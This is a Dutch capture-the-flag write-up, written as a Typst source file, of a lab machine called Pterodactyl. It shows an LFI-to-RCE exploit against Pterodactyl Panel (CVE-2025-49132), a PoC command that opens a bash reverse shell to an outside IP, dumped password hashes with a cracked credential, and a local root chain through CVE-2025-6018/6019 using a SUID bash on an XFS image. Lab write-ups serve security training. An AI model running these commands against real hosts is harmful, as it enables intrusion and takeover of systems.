#import "/template.typ": article

#document(
  "/writeups/pterodactyl.html",
  title: "Pterodactyl",
  date: datetime(year: 2026, month: 2, day: 11),
  keywords: ("linux", "medium"),
)[
  #show: article

  Rondkijkend op de hoofdpagina dan lijkt dit iets om Minecraft servers te
  hosten. Er is een changelog aanwezig en met fuzzing en rondklikken vind ik al
  vrij snel het volgende:

  - Meerdere subdomeinen, `play.pterodactyl.htb` / `panel.pterodactyl.htb`
  - Een interessante pagina op `/phpinfo.php`

  = Panel

  Voor nu lijkt `panel.pterodactyl.htb` het interessants. Een zoekactie op CVE
  en ik vind CVE-2025-49132. Kort gezegd zit er in het `/locales` endpoint een
  LFI die via PHP filters verder is uit te breiden naar RCE.

  ```http
  GET /locales/locale.json?locale=../../../pterodactyl&namespace=config/database HTTP/1.1
  ```

  Met een snelle google kom ik de volgende POC tegen die de RCE automatiseert
  #link(
    "https://github.com/YoyoChaud/CVE-2025-49132/blob/main/exploit.py#L404",
  )[Github link]. Uitvoeren als volgt geeft een revshell:

  ```sh
  ./poc.py \
      --rce-cmd '/bin/bash -i >& /dev/tcp/10.10.15.129/9000 0>&1' \
      --pear-dir '/usr/share/php/PEAR' \
      http://panel.pterodactyl.htb
  ```

  #quote[
    De PEAR dir heb ik hier uit de phpinfo gehaald die eerder gepost is. Voor
    meer info over hoe en wat random dit exploiteren check #link(
      "https://labs.watchtowr.com/form-tools-we-need-to-talk-about-php/",
    )[deze blog].
  ]

  = Privesc wwwrun -> X

  In `/etc/passwd` vind ik de volgende users die aanwezig zijn op deze machine:

  ```
  headmonitor
  phileasfogg3
  wwwrun <-- Dit is de user waarmee de reverse shell was verkregen
  ```

  Maar geluk wil dat er een DB draait waar we de volgende gegevens uit kunnen
  halen:

  ```
  +----+--------------+--------------------------------------------------------------+
  | id | username     | password                                                     |
  +----+--------------+--------------------------------------------------------------+
  |  2 | headmonitor  | $2y$10$3WJht3/5GOQmOXdljPbAJet2C6tHP4QoORy1PSj59qJrU0gdX5gD2 |
  |  3 | phileasfogg3 | $2y$10$PwO0TBZA8hLB6nuSsxRqoOuXuGi3I4AVVN2IgE7mZJLzky1vGC9Pi |
  +----+--------------+--------------------------------------------------------------+
  ```

  Deze password hashes door hashcat gehaald en hiermee vind ik de credentials
  `phileasfogg3:!QAZ2wsx`. Deze zijn zo te zien ook te gebruiken voor SSH.

  = Privesc root

  Via de databases toegang is het ook mogelijk om `phileasfogg3` een admin te
  maken in de omgeving. Hiermee zie ik op `panel.pterodactyl.htb` een server
  draaien voor Minecraft maar deze is wel nog aan het opstarten. Wat de
  suggestie werkt dat er mogelijk een container omgeving, zoals docker, aanwezig
  is.

  Veel getest maar ik krijg de server niet draaiend. Heb wel een CVE gevonden
  die mogelijk interessant kan zijn, het gaat dan om #link(
    "https://cdn2.qualys.com/2025/06/17/suse15-pam-udisks-lpe.txt",
  )[CVE-2025-6018 en CVE-2025-6019]. Met het volgen van de stappen uit de link
  heb ik uiteindelijk root gekregen. Hieronder de gemaakte stappen.

  - Check op een active user met:
    `gdbus call --system --dest org.freedesktop.login1 --object-path /org/freedesktop/login1 --method org.freedesktop.login1.Manager.CanReboot`
  - Zo nee voeg `XDG_SEAT OVERRIDE=seat0` en `XDG_VTNR OVERRIDE=1` toe aan
    `~/.pam_environment`
  - Log opnieuw in en als de omgeving vatbaar is voor CVE-2025-6018 dan ben je
    nu een active user

  Als active user kan je net wat extra dingen.

  ```bash
  grep -rl 'allow_active.*yes' /usr/share/polkit-1/actions
  ```

  In dit geval gaat het om
  `/usr/share/polkit-1/actions/org.freedesktop.UDisks2.policy` en CVE-2025-6019.
  Zie hiervoor ook de eerder genoemde blog voor meer info maar het komt neer op:

  - Maak lokaal een `xfs` volume met daarin `/bin/bash` met suid bit gezet
  - Kopieer deze naar de target
  - Gebruik dit volume in een while loop
  - Resize het image, dit crashed maar laat wel een `/tmp/blockdev.xxxx/` achter
  - In dat temp bestand staat `/bin/bash` met de suid bit waarmee we root hebben
    `/tmp/blockdev.xxxx/bash -p`
]
